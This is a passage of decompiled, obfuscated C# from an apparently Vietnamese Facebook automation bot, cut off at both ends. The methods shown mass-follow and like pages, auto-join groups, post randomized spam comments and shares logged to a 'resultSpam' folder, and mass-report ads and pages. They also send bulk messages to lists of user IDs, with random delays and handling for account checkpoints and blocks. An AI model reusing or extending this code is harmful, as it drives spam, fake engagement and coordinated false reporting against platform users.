			method_123(B6802313, BF1529BC + GClass18.EB2AF72C("Đang") + $" {string_3} ({num2 + 1}/{num})...");
			string text3 = "";
			if (flag)
			{
				lock (F796108A)
				{
					if (F796108A[string_4].Count > 0)
					{
						text3 = F796108A[string_4].smethod_7();
						F796108A[string_4].Remove(text3);
					}
				}
			}
			else if (F796108A[string_4].Count > 0)
			{
				if (list.Count == 0)
				{
					list = new List<string>(F796108A[string_4]);
				}
				text3 = list.smethod_7();
				list.Remove(text3);
			}
			string text4 = "";
			if (list2.Count == 0)
			{
				list2 = new List<string>(collection);
			}
			if (list2.Count > 0)
			{
				text4 = list2.smethod_7();
				list2.Remove(text4);
			}
			string value = a00DA00E_0.method_70(text3, text4);
			if (string.IsNullOrEmpty(value))
			{
				num4++;
				if (num4 >= num5)
				{
					break;
				}
				continue;
			}
			num2++;
			if (!(text2 != ""))
			{
			}
			if (num2 >= num)
			{
				break;
			}
			if (E638E032.bool_0)
			{
				D6AECB1B(B6802313, BF1529BC + GClass18.EB2AF72C("Đang") + string.Format(" {0} ({1}/{2}/{3}), {4} {{time}}s...", string_3, num2, num3, num, GClass18.EB2AF72C("đợi")), fCAC748E, e29F);
			}
			else
			{
				D6AECB1B(B6802313, BF1529BC + GClass18.EB2AF72C("Đang") + string.Format(" {0} ({1}/{2}), {3} {{time}}s...", string_3, num2, num, GClass18.EB2AF72C("đợi")), fCAC748E, e29F);
			}
		}
		if (E638E032.bool_0)
		{
			string_2 = $"{num2}/{num3}/{num}";
		}
		else
		{
			string_2 = $"{num2}";
		}
		return 0;
	}

	public int method_90(ref string B8231F26, int int_3, string C8BC5D03, A00DA00E a00DA00E_0, GClass8 A9AD4705, string D2985518)
	{
		int bA38C = A9AD4705.method_4("nudSoLuongFrom", 1);
		int f6183B = A9AD4705.method_4("nudSoLuongTo", 1);
		int fCAC748E = A9AD4705.method_4("nudDelayFrom", 3);
		int e29F = A9AD4705.method_4("nudDelayTo", 5);
		string text = A9AD4705.method_1("txtToCookie");
		bool flag = A9AD4705.method_5("ckbLeavePage");
		int num = a00DA00E_0.D9AD2D17(bA38C, f6183B);
		string value = Regex.Match(text, "c_user=(\\d+)").Groups[1].Value;
		int num2 = 0;
		List<string> list = a00DA00E_0.E00AC1A2();
		if (list.Count != 0 && !(value == ""))
		{
			for (int i = 0; i < list.Count; i++)
			{
				method_123(int_3, C8BC5D03 + GClass18.EB2AF72C("Đang") + $" {D2985518} ({num2}/{list.Count})...");
				string text2 = list[i];
				if (a00DA00E_0.method_71(text2, value) && a00DA00E_0.method_69(text, text2))
				{
					num2++;
					if (flag && a00DA00E_0.method_73(text2, ""))
					{
					}
				}
				a00DA00E_0.method_74("");
				if (num2 >= num)
				{
					break;
				}
				D6AECB1B(int_3, C8BC5D03 + GClass18.EB2AF72C("Đang") + string.Format(" {0} ({1}/{2}), {3} {{time}}s...", D2985518, num2, list.Count, GClass18.EB2AF72C("đợi")), fCAC748E, e29F);
			}
		}
		B8231F26 = $"{num2}/{list.Count}";
		return 0;
	}

	public int method_91(ref int int_3, int int_4, string string_2, A00DA00E a00DA00E_0, GClass8 gclass8_0, string string_3, int int_5)
	{
		int fCAC748E = gclass8_0.method_4("nudDelayFrom");
		int e29F = gclass8_0.method_4("nudDelayTo");
		List<string> list = gclass8_0.method_3("txtUid");
		int_3 = 0;
		try
		{
			for (int i = 0; i < list.Count; i++)
			{
				if (!a00DA00E_0.method_3())
				{
					string text = list[i];
					method_123(int_4, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({int_3 + 1}/{list.Count})...");
					try
					{
						a00DA00E_0.method_14("https://facebook.com/" + text + "/about");
						a00DA00E_0.method_40(2.0);
						string string_4 = "[{\"name\":\"id\", \"value\":\"" + text + "\", \"type\":\"text\"}]";
						string json = a00DA00E_0.EC39B39B((int_5 == 0) ? "FollowWWW" : "LikePageWWW", string_4);
						JObject jObject = JObject.Parse(json);
						if (Convert.ToBoolean(jObject["success"]))
						{
							a00DA00E_0.F49F5326();
							int_3++;
							D6AECB1B(int_4, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({int_3}/{list.Count}), đợi {{time}}s...", fCAC748E, e29F);
							continue;
						}
						string text2 = jObject["error"]!.ToString();
						string text3 = text2;
						if (!(text3 == "fb_blocked"))
						{
							if (text3 == "checkpoint")
							{
								goto IL_019a;
							}
							continue;
						}
						a00DA00E_0.Boolean_6 = true;
						goto IL_019a;
					}
					catch (Exception)
					{
					}
					continue;
				}
				return -2;
			}
		}
		catch
		{
		}
		goto IL_019a;
		IL_019a:
		return int_3;
	}

	public int method_92(int int_3, string string_2, A00DA00E a00DA00E_0, GClass8 gclass8_0, string string_3)
	{
		try
		{
			int num = gclass8_0.method_4("nudSoLuongBanBeFrom");
			int int_4 = gclass8_0.method_4("nudSoLuongBanBeTo");
			int num2 = GClass6.F5939B1A(num, int_4);
			gclass8_0.method_6("nudSoLuongFrom", gclass8_0.method_4("nudSoLuongBaiVietFrom"));
			gclass8_0.method_6("nudSoLuongTo", gclass8_0.method_4("nudSoLuongBaiVietTo"));
			List<string> list = a00DA00E_0.method_52();
			for (int i = 0; i < num2; i++)
			{
				if (list.Count == 0)
				{
					break;
				}
				string text = list.smethod_7();
				list.Remove(text);
				string text2 = "https://mobile.facebook.com/profile.php?id=" + text;
				gclass8_0.method_6("link", text2);
				F92891B7(int_3, string_2, a00DA00E_0, gclass8_0, $"{string_3} ({i + 1}/{num2}):");
				int item = a00DA00E_0.method_122();
				if (new List<int> { -3, -2, -1, 2 }.Contains(item))
				{
					return -1;
				}
			}
		}
		catch (Exception)
		{
		}
		return 0;
	}

	public int B29D350F(int AA0D2F1A, string string_2, A00DA00E a00DA00E_0, GClass8 A59E3596, string string_3)
	{
		try
		{
			int num = A59E3596.method_4("nudSoLuongNhomFrom");
			int int_ = A59E3596.method_4("nudSoLuongNhomTo");
			int num2 = GClass6.F5939B1A(num, int_);
			A59E3596.method_6("nudSoLuongFrom", A59E3596.method_4("nudSoLuongBaiVietFrom"));
			A59E3596.method_6("nudSoLuongTo", A59E3596.method_4("nudSoLuongBaiVietTo"));
			List<string> source = a00DA00E_0.B79CE921(bool_9: false);
			source = source.Select((string string_0) => string_0.Split('|')[0]).ToList();
			for (int i = 0; i < num2; i++)
			{
				if (source.Count == 0)
				{
					break;
				}
				string text = source.smethod_7();
				source.Remove(text);
				string text2 = "https://mobile.facebook.com/groups/" + text + "?sorting_setting=CHRONOLOGICAL";
				A59E3596.method_6("link", text2);
				F92891B7(AA0D2F1A, string_2, a00DA00E_0, A59E3596, $"{string_3} ({i + 1}/{num2}):");
				int item = a00DA00E_0.method_122();
				if (new List<int> { -3, -2, -1, 2 }.Contains(item))
				{
					return -1;
				}
			}
		}
		catch (Exception)
		{
		}
		return 0;
	}

	public int method_93(int int_3, string AE172FA9, A00DA00E a00DA00E_0, GClass8 gclass8_0, string C78F328E)
	{
		try
		{
			int num = gclass8_0.method_4("nudSoLuongPageFrom");
			int int_4 = gclass8_0.method_4("nudSoLuongPageTo");
			int num2 = GClass6.F5939B1A(num, int_4);
			bool flag = gclass8_0.method_5("ckbLikePage");
			gclass8_0.method_6("nudSoLuongFrom", gclass8_0.method_4("nudSoLuongBaiVietFrom"));
			gclass8_0.method_6("nudSoLuongTo", gclass8_0.method_4("nudSoLuongBaiVietTo"));
			List<string> list = gclass8_0.method_3("txtUid");
			for (int i = 0; i < num2; i++)
			{
				if (list.Count == 0)
				{
					break;
				}
				string text = list.smethod_7();
				list.Remove(text);
				string text2 = "https://mobile.facebook.com/" + text;
				gclass8_0.method_6("link", text2);
				F92891B7(int_3, AE172FA9, a00DA00E_0, gclass8_0, $"{C78F328E} ({i + 1}/{num2}):");
				int item = a00DA00E_0.method_122();
				if (!new List<int> { -3, -2, -1, 2 }.Contains(item))
				{
					if (flag)
					{
						method_123(int_3, AE172FA9 + GClass18.EB2AF72C("Đang") + $" {C78F328E} ({i + 1}/{num2}): Like page...");
						a00DA00E_0.method_14(a00DA00E_0.DA29D8AA(text, "https://facebook.com") + "/about");
						a00DA00E_0.method_40(2.0);
						_ = "[{\"name\":\"id\", \"value\":\"" + text + "\", \"type\":\"text\"}]";
						a00DA00E_0.EC39B39B("LikePageWWW");
						a00DA00E_0.method_40(2.0);
					}
					continue;
				}
				return -1;
			}
		}
		catch (Exception)
		{
		}
		return 0;
	}

	public int method_94(int int_3, string B93371B9, A00DA00E a00DA00E_0, GClass8 gclass8_0, string string_2, string B806F383 = "")
	{
		string text = method_132(int_3, "cUid");
		int num = gclass8_0.method_4("typeListUid");
		string path = gclass8_0.method_1("txtPathFileUid");
		int minValue = gclass8_0.method_4("nudSoLuongUidFrom");
		int num2 = gclass8_0.method_4("nudSoLuongUidTo");
		int minValue2 = gclass8_0.method_4("nudSoLuongBaiVietFrom");
		int num3 = gclass8_0.method_4("nudSoLuongBaiVietTo");
		int fCAC748E = gclass8_0.method_4("nudDelayFrom");
		int e29F = gclass8_0.method_4("nudDelayTo");
		bool flag = gclass8_0.method_5("ckbInteract");
		bool flag2 = gclass8_0.method_5("ckbComment");
		bool flag3 = gclass8_0.method_5("ckbRunAPI");
		bool c = gclass8_0.method_5("ckbAutoDeleteComment");
		bool flag4 = gclass8_0.method_5("ckbBoQua");
		int minValue3 = gclass8_0.method_4("nudBoQuaFrom");
		int num4 = gclass8_0.method_4("nudBoQuaTo");
		bool flag5 = gclass8_0.method_5("ckbTheoThuTu");
		bool flag6 = gclass8_0.method_5("ckbTuDongThamGiaNhom");
		bool flag7 = gclass8_0.method_5("ckbShareWall");
		bool flag8 = gclass8_0.method_5("ckbSendAnh");
		string aF3E8FA = gclass8_0.method_1("txtAnh");
		bool flag9 = gclass8_0.method_5("ckbTuDongXoaUid");
		bool flag10 = gclass8_0.method_5("ckbUuTienMbasic");
		List<string> list = gclass8_0.method_3("txtCommentEdit", gclass8_0.method_4("cbbTuyChonNoiDungEdit"));
		string text2 = gclass8_0.method_1("typeReaction", "0");
		int num5 = gclass8_0.method_4("typeID", -1);
		int num6 = 0;
		int num7 = 0;
		string text3 = "";
		string item = "";
		Queue<string> queue = new Queue<string>();
		List<string> list2 = new List<string>();
		if (num == 1)
		{
			list2 = File.ReadAllLines(path).ToList();
			list2 = GClass6.smethod_31(list2);
			if (list2.Count == 0)
			{
				return 0;
			}
		}
		else if (!flag9)
		{
			list2 = EAB8FD20(E40C553F[B806F383]);
		}
		List<string> bC0244B = new List<string>();
		List<string> list3 = new List<string>();
		if (flag8)
		{
			bC0244B = GClass6.D32638B4(aF3E8FA);
			list3 = EAB8FD20(bC0244B);
		}
		bool flag11 = false;
		try
		{
			int num8 = E638E032.random_0.Next(minValue, num2 + 1);
			int num9 = 0;
			while (num9 < num8)
			{
				string text4;
				if (!a00DA00E_0.method_3())
				{
					text4 = "";
					if (flag5)
					{
						lock (object_3)
						{
							if (num == 1)
							{
								list2 = File.ReadAllLines(path).ToList();
								list2 = GClass6.smethod_31(list2);
								queue = new Queue<string>(list2);
								if (list2.Count == 0)
								{
									break;
								}
								text4 = queue.Dequeue();
								goto IL_0fe0;
							}
							lock (E40C553F)
							{
								if (E40C553F[B806F383].Count == 0)
								{
									break;
								}
								queue = new Queue<string>(E40C553F[B806F383]);
								text4 = queue.Dequeue();
								goto IL_0fe0;
							}
						}
					}
					if (flag9)
					{
						lock (object_3)
						{
							if (num == 1)
							{
								list2 = File.ReadAllLines(path).ToList();
								list2 = GClass6.smethod_31(list2);
								if (list2.Count == 0)
								{
									break;
								}
								text4 = list2[E638E032.random_0.Next(0, list2.Count)];
								list2.Remove(text4);
								File.WriteAllLines(path, list2);
								goto IL_0fe0;
							}
							lock (E40C553F)
							{
								if (E40C553F[B806F383].Count == 0)
								{
									break;
								}
								text4 = E40C553F[B806F383][E638E032.random_0.Next(0, E40C553F[B806F383].Count)];
								E40C553F[B806F383].Remove(text4);
								goto IL_0fe0;
							}
						}
					}
					if (list2.Count != 0)
					{
						text4 = list2[E638E032.random_0.Next(0, list2.Count)];
						list2.Remove(text4);
						goto IL_0fe0;
					}
					break;
				}
				return -2;
				IL_0fe0:
				do
				{
					IL_0fe0_2:
					text4 = text4.Trim();
					string text5 = "";
					if (!text4.StartsWith("https"))
					{
						if (GClass6.A634CC94(text4.Replace("/posts", "")))
						{
							text4 = text4.Replace("/posts", "");
							switch (num5)
							{
							default:
								text5 = "https://m.facebook.com/" + text4;
								break;
							case 1:
								text5 = "https://m.facebook.com/groups/" + text4;
								break;
							case 0:
							case 2:
								text5 = "https://m.facebook.com/profile.php?id=" + text4;
								if (!GClass6.IsUid(text4))
								{
									text5 += "/posts";
								}
								break;
							}
						}
						else
						{
							text5 = "https://m.facebook.com/" + text4;
						}
					}
					else
					{
						text5 = text4;
					}
					int num14;
					int num15;
					int j;
					if (flag3 && (flag2 || flag7))
					{
						a00DA00E_0.method_14(text5.Replace("https://mobile.facebook.com/", "https://mbasic.facebook.com/"));
						int num10 = a00DA00E_0.method_122();
						if (num10 == 1)
						{
							goto IL_0fe0_2;
						}
						if (new List<int> { -3, -2, -1, 2 }.Contains(num10))
						{
							return -1;
						}
						num6++;
						num7 = 0;
						int num11 = E638E032.random_0.Next(minValue2, num3 + 1);
						int num12 = 0;
						int i = 0;
						if (flag4)
						{
							num12 = E638E032.random_0.Next(minValue3, num4 + 1);
							i += num12;
						}
						if (flag6 && a00DA00E_0.method_28("[action^=\"/a/group/join/\"] input[type=\"submit\"]"))
						{
							a00DA00E_0.F51C9FAA("[action^=\"/a/group/join/\"] input[type=\"submit\"]");
							a00DA00E_0.method_40(2.0);
						}
						List<string> list4 = a00DA00E_0.method_107(text4, num11 + i);
						for (; i < num11 + 10; i++)
						{
							method_123(int_3, B93371B9 + GClass18.EB2AF72C("Đang") + $" {string_2} ({num6}/{num8}:{num7 + 1}/{num11})...");
							if (num7 >= num11)
							{
								break;
							}
							string text6 = list4[i];
							if (gclass8_0.method_5("ckbKhongCommentTrungBaiCu"))
							{
								lock (A6BF470F)
								{
									if (!A6BF470F.ContainsKey(text))
									{
										A6BF470F.Add(text, new List<string>());
									}
									if (method_10(text6))
									{
										continue;
									}
									A6BF470F[text].Add(text6);
									File.AppendAllText(GClass21.smethod_0("configGeneral").method_1("pathResult", "output\\resultSpam") + "\\" + text + ".txt", text6 + Environment.NewLine);
									goto IL_0d78;
								}
							}
							goto IL_0d78;
							IL_0d78:
							if (!flag2)
							{
								continue;
							}
							text3 = CE126100(ref dictionary_1, C29D640E, B806F383, c);
							if (text3 != "")
							{
								string newValue = GClass7.smethod_1(a00DA00E_0);
								text3 = text3.Replace("[u]", newValue);
								text3 = text3.Replace("@[uid:0]", "@[" + text4 + ":0]");
								if (!a00DA00E_0.method_98(text6, text3))
								{
									if (gclass8_0.method_5("ckbKhongCommentTrungBaiCu"))
									{
										lock (A6BF470F)
										{
											A6BF470F[text].Remove(text6);
										}
									}
									if (a00DA00E_0.BBABFCAB == "")
									{
										return 0;
									}
									if (a00DA00E_0.method_3())
									{
										return -2;
									}
									if (a00DA00E_0.method_94())
									{
										return -4;
									}
									string text7 = a00DA00E_0.method_13();
									if (text7.Contains("1501092823525282") || text7.Contains("828281030927956") || (text7.Contains("facebook.com/nt/screen/?params=") && text7.Contains("checkpoint")))
									{
										return 0;
									}
								}
							}
							if (flag7 && !a00DA00E_0.method_99(text6, ""))
							{
								if (a00DA00E_0.BBABFCAB == "")
								{
									return 0;
								}
								if (a00DA00E_0.method_3())
								{
									return -2;
								}
								if (a00DA00E_0.method_94())
								{
									return -4;
								}
								string text8 = a00DA00E_0.method_13();
								if (text8.Contains("1501092823525282") || text8.Contains("828281030927956") || (text8.Contains("facebook.com/nt/screen/?params=") && text8.Contains("checkpoint")))
								{
									return 0;
								}
							}
							num7++;
							D6AECB1B(int_3, B93371B9 + GClass18.EB2AF72C("Đang") + $" {string_2} ({num6}/{num8}:{num7}/{num11}), đơ\u0323i {{time}}s...", fCAC748E, e29F);
						}
					}
					else
					{
						if (flag11)
						{
							text5 = text5.Replace("/posts", "");
						}
						if (flag10)
						{
							text5 = text5.Replace(Regex.Match(text5, "https://.*?facebook").Value, "https://mbasic.facebook") + "?v=timeline";
						}
						a00DA00E_0.method_14(text5);
						int num13 = a00DA00E_0.method_122();
						if (num13 == 1)
						{
							goto IL_0fe0_2;
						}
						if (new List<int> { -3, -2, -1, 2 }.Contains(num13))
						{
							return -1;
						}
						num14 = a00DA00E_0.C3250D05();
						if (num14 == 1)
						{
							if (!flag11)
							{
								flag11 = true;
								a00DA00E_0.method_48();
								a00DA00E_0.B33FF529();
								goto IL_0fe0_2;
							}
							a00DA00E_0.method_54();
							a00DA00E_0.E49C4AB9(300, 0);
						}
						num6++;
						num7 = 0;
						num15 = E638E032.random_0.Next(minValue2, num3 + 1);
						int num16 = 0;
						j = 1;
						if (flag4)
						{
							num16 = E638E032.random_0.Next(minValue3, num4 + 1);
							j += num16;
						}
						if (!flag6)
						{
							goto IL_0696;
						}
						if (!a00DA00E_0.F51C9FAA("a[data-ajaxify-href*=\"invite_response=accept\"]"))
						{
							if (!a00DA00E_0.method_28("[use=\"special\"]", 5.0))
							{
								goto IL_0696;
							}
							a00DA00E_0.F51C9FAA("[use=\"special\"]");
							a00DA00E_0.method_41(2, 3);
							num9--;
						}
						else
						{
							a00DA00E_0.method_41(2, 3);
							num9--;
						}
					}
					goto IL_0fd5;
					IL_0fd5:
					num9++;
					goto IL_0243;
					IL_0696:
					string text9 = ((num14 == 1) ? "//*[@aria-posinset]" : a00DA00E_0.D817272A(0.0, new List<string> { "//*[contains(@data-store, \"linkdata\")]", "//*[@data-module-role=\"TOP_PUBLIC_POSTS\"]//*[@data-module-result-type=\"story\"]/div", "//article[.//footer]" }));
					if (a00DA00E_0.method_28(text9, 5.0))
					{
						for (; j < num15 + 10 && num7 < num15; j++)
						{
							method_123(int_3, B93371B9 + GClass18.EB2AF72C("Đang") + $" {string_2} ({num6}/{num8}:{num7 + 1}/{num15})...");
							int num13 = a00DA00E_0.method_122();
							string text12;
							if (num13 != 1)
							{
								if (!new List<int> { -3, -2, -1, 2 }.Contains(num13))
								{
									string text10 = $"({text9})[{j}]";
									if (!a00DA00E_0.method_28(text10))
									{
										for (int k = 0; k < 3; k++)
										{
											a00DA00E_0.F13AE93C(10000);
											if (a00DA00E_0.method_28(text10, 10.0))
											{
												break;
											}
										}
										if (!a00DA00E_0.method_28(text10))
										{
											break;
										}
									}
									a00DA00E_0.DC108C3D(text10);
									if (flag)
									{
										GClass8 gClass = new GClass8();
										string text11 = text2.Split(new char[1] { '|' }, StringSplitOptions.RemoveEmptyEntries).ToList().smethod_7();
										gClass.method_6("reaction", text11);
										a00DA00E_0.D79CD009(num14, gClass, j);
									}
									if (flag2 || flag8)
									{
										if (flag2)
										{
											text3 = CE126100(ref dictionary_1, C29D640E, B806F383, c);
											if (text3 != "")
											{
												text3 = GClass6.C61F4EB9(text3);
												string newValue2 = GClass7.smethod_1(a00DA00E_0);
												text3 = text3.Replace("[u]", newValue2);
												text3 = text3.Replace("@[uid:0]", "@[" + text4 + ":0]");
											}
										}
										if (flag8)
										{
											if (list3.Count == 0)
											{
												list3 = EAB8FD20(bC0244B);
											}
											item = list3[E638E032.random_0.Next(0, list3.Count)];
											list3.Remove(item);
										}
										text12 = "";
										if (num14 != 1 && gclass8_0.method_5("ckbKhongCommentTrungBaiCu"))
										{
											text12 = a00DA00E_0.method_16($"return JSON.parse(document.querySelectorAll('[data-store*=\"linkdata\"]')[{j}].querySelector('[data-sigil=\"feed-ufi-focus feed-ufi-trigger ufiCommentLink mufi-composer-focus\"]').getAttribute('data-click')).target_id").ToString();
											lock (A6BF470F)
											{
												if (!A6BF470F.ContainsKey(text))
												{
													A6BF470F.Add(text, new List<string>());
												}
												if (method_10(text12))
												{
													continue;
												}
												A6BF470F[text].Add(text12);
												File.AppendAllText(GClass21.smethod_0("configGeneral").method_1("pathResult", "output\\resultSpam") + "\\" + text + ".txt", text12 + Environment.NewLine);
												goto IL_09f8;
											}
										}
										goto IL_09f8;
									}
									goto IL_0af8;
								}
								return -1;
							}
							goto IL_0b87;
							IL_09f8:
							GClass8 gClass2 = new GClass8();
							if (flag2)
							{
								gClass2.method_6("content", text3);
							}
							if (flag8)
							{
								gClass2.method_6("image", item);
							}
							gClass2.method_6("ckbEditComment", gclass8_0.method_5("ckbEditComment"));
							gClass2.method_6("nudDelayEditFrom", gclass8_0.method_4("nudDelayEditFrom"));
							gClass2.method_6("nudDelayEditTo", gclass8_0.method_4("nudDelayEditTo"));
							gClass2.method_6("contentEdit", list.smethod_7());
							bool flag12 = a00DA00E_0.E9924C9B(num14, gClass2, j);
							if (text12 != "" && !flag12 && gclass8_0.method_5("ckbKhongCommentTrungBaiCu"))
							{
								lock (A6BF470F)
								{
									A6BF470F[text].Remove(text12);
								}
							}
							goto IL_0af8;
							IL_0af8:
							if (flag7)
							{
								GClass8 fC36571F = new GClass8();
								a00DA00E_0.DFB5F58D(num14, fC36571F, j);
							}
							num7++;
							D6AECB1B(int_3, B93371B9 + GClass18.EB2AF72C("Đang") + $" {string_2} ({num6}/{num8}:{num7}/{num15}), đơ\u0323i {{time}}s...", fCAC748E, e29F);
						}
					}
					goto IL_0fd5;
					IL_0b87:;
				}
				while (num7 == 0);
				break;
				IL_0243:;
			}
		}
		catch
		{
			num6 = -1;
		}
		if (flag11)
		{
			a00DA00E_0.method_49();
		}
		return num6;
	}

	private string CE126100(ref Dictionary<string, List<string>> dictionary_27, Dictionary<string, List<string>> dictionary_28, string string_2, bool C3850831)
	{
		string result = "";
		lock (dictionary_27)
		{
			if (dictionary_27[string_2].Count == 0)
			{
				if (C3850831)
				{
					return "";
				}
				if (dictionary_28[string_2].Count == 0)
				{
					return "";
				}
				dictionary_27[string_2] = new List<string>(dictionary_28[string_2]);
			}
			int index = dictionary_27[string_2].smethod_6();
			result = dictionary_27[string_2][index];
			dictionary_27[string_2].RemoveAt(index);
		}
		return result;
	}

	public int method_95(int BC8BFE9F, string F4920D93, A00DA00E a00DA00E_0, GClass8 DD19180C, string string_2 = "")
	{
		string text = method_132(BC8BFE9F, "cUid");
		method_132(BC8BFE9F, "cPassword");
		method_132(BC8BFE9F, "cFa2");
		List<string> list = DD19180C.method_3("txtIdAds");
		int minValue = DD19180C.method_4("nudSoLuongFrom");
		int num = DD19180C.method_4("nudSoLuongTo");
		int num2 = E638E032.random_0.Next(minValue, num + 1);
		int minValue2 = DD19180C.method_4("nudDelayFrom");
		int num3 = DD19180C.method_4("nudDelayFrom");
		List<string> list2 = DD19180C.method_3("typeReport");
		int result = 0;
		string text2 = "";
		try
		{
			string text3 = a00DA00E_0.method_37();
			string aEBFB3A = "loc=vi_VN&ref=m_touch_locale_selector&should_redirect=false&fb_dtsg=" + text3 + "&jazoest=22683&lsd=&__dyn=&__csr=&__req=m&__a=&__user=" + text;
			a00DA00E_0.E2081328("https://m.facebook.com/intl/ajax/save_locale", aEBFB3A);
			for (int i = 0; i < num2; i++)
			{
				if (list.Count == 0)
				{
					break;
				}
				text2 = list[E638E032.random_0.Next(0, list.Count)];
				list.Remove(text2);
				a00DA00E_0.method_14("https://www.facebook.com/ads/library/?active_status=all&ad_type=all&country=VN&q=" + text2 + "&search_type=keyword_unordered&media_type=all");
				a00DA00E_0.method_40(1.0);
				if (a00DA00E_0.method_28("[aria-busy=\"false\"] [data-sscoverage-ignore=\"true\"]", 20.0))
				{
					a00DA00E_0.DC108C3D("[aria-busy=\"false\"] [data-sscoverage-ignore=\"true\"]");
					a00DA00E_0.method_40(1.0);
					a00DA00E_0.E4A9D981("[aria-busy=\"false\"] [data-sscoverage-ignore=\"true\"]");
					a00DA00E_0.method_40(1.0);
					if (a00DA00E_0.method_28("[role=\"menuitem\"] [data-sscoverage-ignore=\"true\"]", 20.0))
					{
						a00DA00E_0.E4A9D981("[role=\"menuitem\"] [data-sscoverage-ignore=\"true\"]");
						a00DA00E_0.method_40(1.0);
						if (a00DA00E_0.method_28("[role=\"dialog\"] [role=\"button\"]", 20.0))
						{
							a00DA00E_0.method_40(5.0);
							a00DA00E_0.F51C9FAA("[role=\"dialog\"] [role=\"button\"]|" + Convert.ToInt32(list2[E638E032.random_0.Next(0, list2.Count)]));
							a00DA00E_0.method_40(3.0);
							if (a00DA00E_0.method_28("[aria-label=\"Xong\"]", 10.0))
							{
								a00DA00E_0.E4A9D981("[aria-label=\"Xong\"]");
								a00DA00E_0.method_40(1.0);
								method_123(BC8BFE9F, F4920D93 + GClass18.EB2AF72C("Đang report ") + text2 + "...");
							}
						}
					}
				}
				a00DA00E_0.method_40(E638E032.random_0.Next(minValue2, num3 + 1));
			}
		}
		catch
		{
		}
		return result;
	}

	public int method_96(int A9235227, string BB3EE134, A00DA00E B2080019, GClass8 B6A42F3F, string string_2)
	{
		List<string> list = B6A42F3F.method_3("txtId");
		int count = list.Count;
		B6A42F3F.method_4("nudDelayFrom", 3);
		B6A42F3F.method_4("nudDelayFrom", 3);
		int result = 0;
		try
		{
			B2080019.B33FF529();
			for (int i = 0; i < count; i++)
			{
				if (list.Count == 0)
				{
					break;
				}
				string text = list.smethod_7();
				list.Remove(text);
				method_123(A9235227, BB3EE134 + GClass18.EB2AF72C("Đang") + $" {string_2} ({i + 1}/{count})...");
				B2080019.method_14(text.StartsWith("http") ? text : ("https://m.facebook.com/" + text));
				B2080019.method_40(1.0);
				if (B2080019.EC39B39B("ReportPage") == "true")
				{
					method_123(A9235227, BB3EE134 + GClass18.EB2AF72C("Đang") + $" {string_2} ({i + 1}/{count}), delay {{time}}s...", 3);
				}
			}
		}
		catch
		{
		}
		return result;
	}

	public int method_97(int int_3, string D8B94DBC, A00DA00E D212D133, GClass8 D539E816, string string_2, string string_3)
	{
		int minValue = D539E816.method_4("nudSoLuongUidFrom");
		int num = D539E816.method_4("nudSoLuongUidTo");
		int minValue2 = D539E816.method_4("nudSoLuongAnhFrom");
		int num2 = D539E816.method_4("nudSoLuongAnhTo");
		int fCAC748E = D539E816.method_4("nudDelayFrom");
		int e29F = D539E816.method_4("nudDelayTo");
		bool flag = D539E816.method_5("ckbNhanTinVanBan");
		bool flag2 = D539E816.method_5("ckbAutoDeleteComment");
		bool flag3 = D539E816.method_5("ckbSendAnh");
		string aF3E8FA = D539E816.method_1("txtAnh");
		int num3 = D539E816.method_4("typeDoiTuong");
		bool flag4 = D539E816.method_5("ckbTuDongXoaUid");
		bool flag5 = D539E816.method_5("ckbTuongTacKhiNhanTin");
		int num4 = D539E816.method_4("typeTuongTacKhiNhanTin");
		if (num3 != 0)
		{
			flag4 = false;
		}
		if (dictionary_9[string_3].Count == 0)
		{
			return 0;
		}
		int num5 = 0;
		List<string> bC0244B = new List<string>();
		List<string> list = new List<string>();
		if (flag3)
		{
			bC0244B = GClass6.D32638B4(aF3E8FA);
			list = EAB8FD20(bC0244B);
		}
		int num6 = 0;
		bool flag6 = false;
		try
		{
			int num7 = E638E032.random_0.Next(minValue, num + 1);
			if (new List<int> { 0, 1, 2 }.Contains(num3))
			{
				List<string> list2 = new List<string>();
				switch (num3)
				{
				case 0:
					list2 = new List<string>(dictionary_2[string_3]);
					break;
				case 1:
					list2 = D212D133.method_52();
					break;
				case 2:
					list2 = D212D133.method_53();
					break;
				}
				for (int num8 = 0; num8 < num7; num8++)
				{
					string text;
					if (!D212D133.method_3())
					{
						text = "";
						if (flag4)
						{
							lock (dictionary_2)
							{
								if (dictionary_2[string_3].Count == 0)
								{
									break;
								}
								text = dictionary_2[string_3][E638E032.random_0.Next(0, dictionary_2[string_3].Count)];
								dictionary_2[string_3].Remove(text);
								goto IL_027d;
							}
						}
						if (list2.Count != 0)
						{
							text = list2[E638E032.random_0.Next(0, list2.Count)];
							list2.Remove(text);
							goto IL_027d;
						}
						break;
					}
					return -2;
					IL_027d:
					method_123(int_3, D8B94DBC + GClass18.EB2AF72C("Đang") + $" {string_2} ({num5 + 1}/{num7})...");
					if (flag5 && num4 == 0)
					{
						D212D133.method_14("https://mobile.facebook.com/" + (GClass6.A634CC94(text) ? ("profile.php?id=" + text) : text));
						D212D133.method_59();
						method_73(int_3, D8B94DBC, D212D133, D539E816);
					}
					do
					{
						D212D133.method_14("https://mobile.facebook.com/messages/read/?fbid=" + text);
						num6 = D212D133.method_122();
					}
					while (num6 == 1);
					int num9;
					List<string> list3;
					string text2;
					if (!new List<int> { -3, -2, -1, 2 }.Contains(num6))
					{
						num9 = D212D133.C3250D05();
						if (num9 == 1)
						{
							if (!flag6)
							{
								flag6 = true;
								D212D133.method_48();
								D212D133.B33FF529();
								D212D133.method_14("https://www.facebook.com/messages/t/" + text);
								D212D133.method_40(3.0);
							}
							D212D133.method_54();
						}
						list3 = new List<string>();
						if (flag3)
						{
							int num10 = E638E032.random_0.Next(minValue2, num2 + 1);
							for (int i = 0; i < num10; i++)
							{
								if (list.Count == 0)
								{
									list = EAB8FD20(bC0244B);
								}
								string item = list[E638E032.random_0.Next(0, list.Count)];
								list.Remove(item);
								list3.Add(item);
							}
						}
						text2 = "";
						if (flag)
						{
							lock (DF31C313)
							{
								if (DF31C313[string_3].Count != 0)
								{
									goto IL_0483;
								}
								if (flag2)
								{
									break;
								}
								DF31C313[string_3] = EAB8FD20(dictionary_9[string_3]);
								goto IL_0483;
								IL_0483:
								text2 = DF31C313[string_3][0];
								DF31C313[string_3].Remove(text2);
								goto IL_04bb;
							}
						}
						goto IL_04bb;
					}
					return -1;
					IL_04bb:
					if ((num9 == 1) ? D212D133.D2AD1C91(text2, string.Join("|", list3)) : D212D133.method_114(text2, string.Join("|", list3)))
					{
						num5++;
